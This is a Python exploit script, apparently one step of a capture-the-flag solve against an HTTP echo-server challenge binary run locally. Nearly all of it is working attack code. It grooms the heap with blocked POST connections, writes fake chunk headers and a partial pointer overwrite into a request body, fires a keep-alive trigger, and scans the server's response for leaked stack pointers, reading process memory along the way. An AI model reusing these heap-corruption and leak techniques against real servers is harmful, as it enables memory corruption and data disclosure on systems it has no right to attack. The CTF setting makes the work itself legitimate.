#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import re
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


remote = load("s52r", ROOT / "solve" / "attempt-codex-52" / "source_self_remote.py")
p9 = remote.p9
s52 = remote.s52


def p64(x: int) -> bytes:
    return (x & ((1 << 64) - 1)).to_bytes(8, "little")


def u64(b: bytes) -> int:
    return int.from_bytes(b, "little")


def recv_response(sock: socket.socket, timeout: float = 3.0) -> bytes:
    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.15)
    while time.time() < end:
        try:
            c = sock.recv(8192)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        out += c
        if b"\r\n\r\n" in out:
            head, body = bytes(out).split(b"\r\n\r\n", 1)
            m = re.search(br"Content-Length: (\d+)", head)
            if m and len(body) >= int(m.group(1)):
                break
    return bytes(out)


def scan_stack_ptrs(body: bytes):
    hits = []
    for off in range(0, len(body) - 8, 8):
        v = u64(body[off:off + 8])
        if 0x700000000000 <= v <= 0x7fffffffffff and (v & 0xfff) == 0x640:
            hits.append((off, v))
    return hits


def build_partial_payload(p_low16: int, source_to_victim: int, conn_delta: int) -> bytes:
    p = source_to_victim
    fake_chunk = p + p9.FAKE_CHUNK_OFF
    fake_user = fake_chunk + 0x10
    b_chunk = p + conn_delta
    span = b_chunk + 0x10 + 3
    buf = bytearray(b"C" * span)

    # Old victim is Host-last: Content-Length chunk at S+0x10, Host at S+0x40,
    # body at P. Stop victim cleanup at Host and shrink body free.
    buf[0x10:0x18] = p64(0)
    buf[0x18:0x20] = p64(0x31)
    buf[0x40:0x48] = p64(0)
    buf[0x48:0x50] = p64(0x21)
    buf[0x50:0x58] = p64(0)
    buf[0x58:0x60] = p64(0)
    body_hdr = p - 0x10
    small = 0x31
    next_off = body_hdr + (small & ~0xF)
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(small)
    buf[next_off:next_off + 8] = p64(small & ~0xF)
    buf[next_off + 8:next_off + 16] = p64(0x41)
    buf[next_off + 0x40 + 8:next_off + 0x40 + 16] = p64(0x1)

    f = fake_chunk
    fu = fake_user
    buf[f:f + 8] = p64(0)
    buf[f + 8:f + 16] = p64(p9.FAKE_SIZE | 1)
    buf[fu:fu + 8] = p64(0)
    buf[fu + 8:fu + 16] = p64(0)
    nxt = fake_chunk + p9.FAKE_SIZE
    buf[nxt:nxt + 8] = p64(p9.FAKE_SIZE)
    buf[nxt + 8:nxt + 16] = p64(0x41)
    buf[nxt + 0x40 + 8:nxt + 0x40 + 16] = p64(0x1)

    b = b_chunk
    buf[b:b + 8] = p64(0)
    buf[b + 8:b + 16] = p64(0x31)
    fake_low24 = (p_low16 + p9.FAKE_CHUNK_OFF + 0x10) & 0xFFFFFF
    buf[b + 0x10:b + 0x13] = fake_low24.to_bytes(3, "little")
    return bytes(buf)


def blocked_new(t: remote.Target, i: int, length: int = 0x320) -> socket.socket:
    return remote.blocked_post_hlast(t, f"/P9NEW{i:02d}", length + i, b"Z")


def connection_trigger(t: remote.Target) -> socket.socket:
    s = t.connect()
    # Connection is the cleanup-list head and remains find_header()-reachable
    # after its next pointer is partially retargeted to the fake Header.
    s.sendall(b"GET /p9trigger HTTP/1.1\r\nHost: x\r\nA: AAAAMARK111XXXXXXXXXXX\r\nConnection: keep-alive\r\n")
    return s


def run_once(verbose: bool = False, burns: int = 1, new_workers: int = 8, old_len: int = 0x5000) -> tuple[list[tuple[int, int]], bytes]:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    proc = subprocess.Popen(
        ["./chal"],
        cwd=handout,
        env={**os.environ, "GLIBC_TUNABLES": p9.TUNABLES},
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        start_new_session=True,
    )
    socks: list[socket.socket] = []
    try:
        p9.wait_server(proc)
        t = remote.Target("127.0.0.1", 9999, False)
        hb, lb = remote.p7_leak_host(t, verbose, keep_open=False)
        remote.prewarm_hlast(t, p9.PRESPAWN)
        for i in range(burns):
            socks.append(remote.blocked_post_hlast(t, f"/P9BURN{i}", 0x400, b"Q"))
            time.sleep(0.005)

        old_tail = 0x800
        p9.VICTIM_LEN = old_len
        p9.VICTIM_PRIME = old_len - old_tail
        old_source = remote.blocked_post_hlast(t, "/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        old_victim = remote.blocked_post_hlast(t, "/VICTIM15", old_len, b"V" * (old_len - old_tail)); socks.append(old_victim); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        old_trigger = connection_trigger(t); socks.append(old_trigger); time.sleep(0.05)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
        time.sleep(0.2)

        maps = s52.p5.parse_maps(proc.pid)
        frames = s52.p5.readn_frames(proc.pid, s52.p5.base_for(maps, "/chal"))
        srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
        victims = [f for f in frames if int(f["length"]) == old_len]
        if not srcs or not victims:
            raise RuntimeError("missing old source/victim frame")
        saddr = int(srcs[-1]["data"])
        paddr = int(victims[-1]["data"])
        p_delta = paddr - saddr
        p_low16 = paddr & 0xFFFF
        bps = []
        for h in s52.p5.find_bytes(proc.pid, b"keep-alive"):
            mp = s52.p5.mapping_for(maps, h)
            if mp and mp.contains(paddr):
                # value starts at chunk+0x20+len("Connection")+1
                bps.append(h - 0x2b - paddr)
        if verbose:
            print(f"layout heap={hb:#x} S={saddr:#x} P={paddr:#x} P-S={p_delta:#x} P_low16={p_low16:#x} B-P={bps[:3]}", flush=True)
        if p_delta != 0x70:
            raise RuntimeError(f"non-compact p9 layout P-S={p_delta:#x}; try a different burns count")

        if not bps:
            raise RuntimeError("missing Connection trigger chunk")
        conn_delta = bps[0]
        payload = build_partial_payload(p_low16, p_delta, conn_delta)
        old_source.sendall(payload[len(p9.SRC_MARKER):])
        time.sleep(0.05)
        if verbose:
            def q(addr: int) -> tuple[int, int]:
                data = p9.read_mem(proc.pid, addr, 0x10)
                return u64(data[:8]), u64(data[8:16])

            fake_abs = paddr + p9.FAKE_CHUNK_OFF
            fake_user_abs = fake_abs + 0x10
            b_abs = paddr + conn_delta
            print(f"after payload fake={fake_abs:#x} fake_user={fake_user_abs:#x} B={b_abs:#x}", flush=True)
            print(f"  fake_hdr={q(fake_abs)} fake_user={q(fake_user_abs)}", flush=True)
            print(f"  fake_next={q(fake_abs + p9.FAKE_SIZE)}", flush=True)
            print(f"  B_hdr={q(b_abs)} B_user={q(b_abs + 0x10)}", flush=True)
        old_trigger.sendall(b"\r\n")
        tr = remote.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
        if b"Try Harder.\n" not in tr:
            time.sleep(0.05)
            if proc.poll() is not None:
                err = proc.stderr.read().decode(errors="replace") if proc.stderr else ""
                raise RuntimeError(f"trigger bad/died: {tr[:80]!r} {err!r}")
            raise RuntimeError(f"trigger bad: {tr[:80]!r}")
        time.sleep(0.1)
        if proc.poll() is not None:
            err = proc.stderr.read().decode(errors="replace") if proc.stderr else ""
            raise RuntimeError(f"died after trigger: {err!r}")

        for i in range(new_workers):
            socks.append(blocked_new(t, i)); time.sleep(0.02)
        time.sleep(0.5)
        if proc.poll() is not None:
            err = proc.stderr.read().decode(errors="replace") if proc.stderr else ""
            raise RuntimeError(f"died after new workers: {err!r}")

        old_victim.sendall(b"D" * old_tail)
        resp = recv_response(old_victim, timeout=5.0)
        if b"\r\n\r\n" not in resp:
            raise RuntimeError(f"no victim response: {resp[:80]!r}")
        body = resp.split(b"\r\n\r\n", 1)[1]
        hits = scan_stack_ptrs(body)
        if verbose:
            print(f"body={len(body):#x} hits={len(hits)}", flush=True)
            for off, ptr in hits[:20]:
                print(f"  hit body+{off:#x}: ptr={ptr:#x} data_slot={ptr - 0x28E0:#x}", flush=True)
        return hits, body
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
        if proc.poll() is None:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except ProcessLookupError:
                pass
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                pass


def main() -> int:
    import argparse

    ap = argparse.ArgumentParser()
    ap.add_argument("--tries", type=int, default=3)
    ap.add_argument("--burns", type=int, default=1)
    ap.add_argument("--new-workers", type=int, default=8)
    ap.add_argument("--old-len", type=lambda x: int(x, 0), default=0x5000)
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()
    for i in range(args.tries):
        try:
            if args.verbose:
                print(f"try {i + 1}/{args.tries}", flush=True)
            hits, _ = run_once(args.verbose, args.burns, args.new_workers, args.old_len)
            print(f"attempt {i + 1}: hits={len(hits)}")
            if hits:
                return 0
        except Exception as e:
            print(f"attempt {i + 1} failed: {e}", file=sys.stderr, flush=True)
            time.sleep(0.2)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
